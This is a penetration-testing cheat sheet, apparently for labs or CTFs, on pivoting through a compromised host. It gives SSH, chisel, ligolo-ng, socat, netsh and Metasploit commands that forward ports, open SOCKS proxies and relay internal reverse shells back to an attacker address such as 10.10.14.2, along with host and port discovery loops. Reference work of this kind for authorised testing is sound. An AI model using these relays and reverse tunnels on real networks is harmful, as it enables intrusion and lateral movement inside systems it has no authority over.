# Pivoting and port forwarding

> **What is going on.** The compromised host can reach networks and local ports you cannot. Pivoting makes it carry your traffic: one port at a time (forward), any destination (SOCKS proxy), or a whole route (ligolo). Traffic the other way — an internal host calling back to you — needs a reverse forward on the pivot. Picture and terms: [00-concepts.md §6](00-concepts.md#6-pivoting-in-one-picture).

Words: **local forward** = a port on my machine leads into their network · **remote/reverse forward** = a port on the pivot leads back to me ·
**dynamic** = SOCKS proxy. `$PIVOT` = the compromised host, `$IN` = an internal host only the pivot can reach.

## 1. What to pick

| Situation | Use |
|---|---|
| A service bound to `127.0.0.1` on the box, you have SSH | `ssh -L` |
| Same, but only a shell (no SSH creds) | chisel reverse, or `ssh -R` **from** the box to you, or socat |
| A whole internal subnet to scan/attack | ligolo-ng (real routes), or SOCKS (`ssh -D` / chisel) + proxychains |
| Internal host must call back to you (reverse shell, SMB capture) | reverse forward on the pivot: `ssh -R`, chisel, socat, `netsh portproxy` |
| Windows pivot | chisel.exe, ligolo agent, `netsh portproxy`, `ssh.exe` (present on Win10/2019+), `plink.exe` |

## 2. SSH

```bash
ssh -L 8080:127.0.0.1:80 user@$PIVOT            # my :8080 → pivot's localhost:80
ssh -L 3306:$IN:3306 user@$PIVOT                # my :3306 → internal host through the pivot
ssh -D 1080 -N -f user@$PIVOT                   # SOCKS5 on my :1080
ssh -R 9001:127.0.0.1:9001 user@$PIVOT          # pivot's :9001 → my :9001 (listen on all pivot IPs needs GatewayPorts yes: -R 0.0.0.0:9001:…)
ssh -J user@$PIVOT user2@$IN                    # jump host
sshuttle -r user@$PIVOT 172.16.1.0/24           # VPN-like, no proxychains (needs python on the pivot)
# from the box back to me (I run sshd; use a throw-away key/user):
ssh -N -f -R 1080 me@$ME                        # reverse dynamic: SOCKS on MY :1080 (OpenSSH ≥ 7.6)
ssh -N -f -R 8000:127.0.0.1:8000 me@$ME -o StrictHostKeyChecking=no
```

Inside an existing SSH session: press `Enter`, then `~C`, then type `-L 8080:127.0.0.1:80` (needs `EnableEscapeCommandline yes` on recent clients).

## 3. chisel (single binary, HTTP transport)

```bash
# me
chisel server -p 8000 --reverse
# pivot
./chisel client $ME:8000 R:socks                       # SOCKS5 on my 127.0.0.1:1080
./chisel client $ME:8000 R:8080:127.0.0.1:80           # my :8080 → pivot localhost:80
./chisel client $ME:8000 R:3389:$IN:3389               # my :3389 → internal RDP
./chisel client $ME:8000 0.0.0.0:9001:127.0.0.1:9001   # pivot :9001 → my :9001 (for reverse shells coming from inside)
```

Windows: same syntax with `chisel.exe`. Second hop: run another chisel server on a different port and chain proxies.

## 4. ligolo-ng (tun interface: scan with normal tools, no proxychains)

```bash
# me (once)
sudo ip tuntap add user $USER mode tun ligolo; sudo ip link set ligolo up
./proxy -selfcert -laddr 0.0.0.0:11601
# pivot
./agent -connect $ME:11601 -ignore-cert
# in the proxy console
session            # pick the agent
ifconfig           # see its networks
start
# me
sudo ip route add 172.16.1.0/24 dev ligolo
# callbacks from inside to me: in the proxy console
listener_add --addr 0.0.0.0:9001 --to 127.0.0.1:9001 --tcp
```

Newer releases can create the interface themselves (`interface_create --name ligolo`, `autoroute`). Reaching the pivot's own
localhost: route the magic address `240.0.0.1/32` to the tun device.

## 5. proxychains

```bash
# /etc/proxychains4.conf, last line:   socks5 127.0.0.1 1080      (keep `proxy_dns` on; use `strict_chain`)
proxychains -q nmap -sT -Pn -n -p 22,80,445,3389,5985 172.16.1.10        # TCP connect only; no ping, no SYN, no UDP
proxychains -q nxc smb 172.16.1.0/24 -u u -p p
proxychains -q evil-winrm -i 172.16.1.10 -u u -p p
curl --socks5-hostname 127.0.0.1:1080 http://172.16.1.10/
ffuf -x socks5://127.0.0.1:1080 -u http://172.16.1.10/FUZZ -w list.txt
# Burp: Settings → Network → Connections → SOCKS proxy.   Firefox: FoxyProxy SOCKS5 127.0.0.1:1080
```

Slow scans through SOCKS: scan few ports, or upload a static `nmap`/use the bash `/dev/tcp` loop from the pivot itself.

## 6. Without extra tools

```bash
# socat relay on the pivot
socat TCP-LISTEN:8080,fork,reuseaddr TCP:$IN:80 &
socat TCP-LISTEN:9001,fork,reuseaddr TCP:$ME:9001 &           # internal reverse shells → me
# netcat relay
rm /tmp/p; mkfifo /tmp/p; nc -lvnp 8080 < /tmp/p | nc $IN 80 > /tmp/p
# iptables (root)
iptables -t nat -A PREROUTING -p tcp --dport 8080 -j DNAT --to-destination $IN:80; iptables -t nat -A POSTROUTING -j MASQUERADE; sysctl -w net.ipv4.ip_forward=1
```

```powershell
# Windows (admin)
netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=8080 connectaddress=172.16.1.10 connectport=80
netsh interface portproxy show all;  netsh interface portproxy reset
netsh advfirewall firewall add rule name="fwd" dir=in action=allow protocol=TCP localport=8080
ssh.exe -N -R 1080 me@10.10.14.2                    # built-in OpenSSH client
plink.exe -ssh -l me -pw pw -R 8080:127.0.0.1:80 10.10.14.2
```

Metasploit: `route add 172.16.1.0/24 <session>` or `run autoroute -s 172.16.1.0/24`, then `auxiliary/server/socks_proxy`; `portfwd add -l 8080 -p 80 -r 172.16.1.10` in meterpreter.

## 7. Discovering what is behind the pivot

```bash
ip a; ip r; arp -a; cat /etc/hosts; cat /etc/resolv.conf
for i in $(seq 1 254); do (ping -c1 -W1 172.16.1.$i >/dev/null 2>&1 && echo 172.16.1.$i) & done; wait
for p in 21 22 80 88 135 139 389 443 445 1433 3306 3389 5985 8080; do (echo >/dev/tcp/172.16.1.10/$p) 2>/dev/null && echo $p; done
```

```powershell
ipconfig /all; arp -a; route print; Get-NetNeighbor
1..254 | % { $ip="172.16.1.$_"; if (Test-Connection -Count 1 -Quiet $ip) { $ip } }
Test-NetConnection 172.16.1.10 -Port 445
```

Double pivot rule: the reverse shell of host 3 must call the **pivot's** internal IP (with a relay/listener there), not your VPN IP.
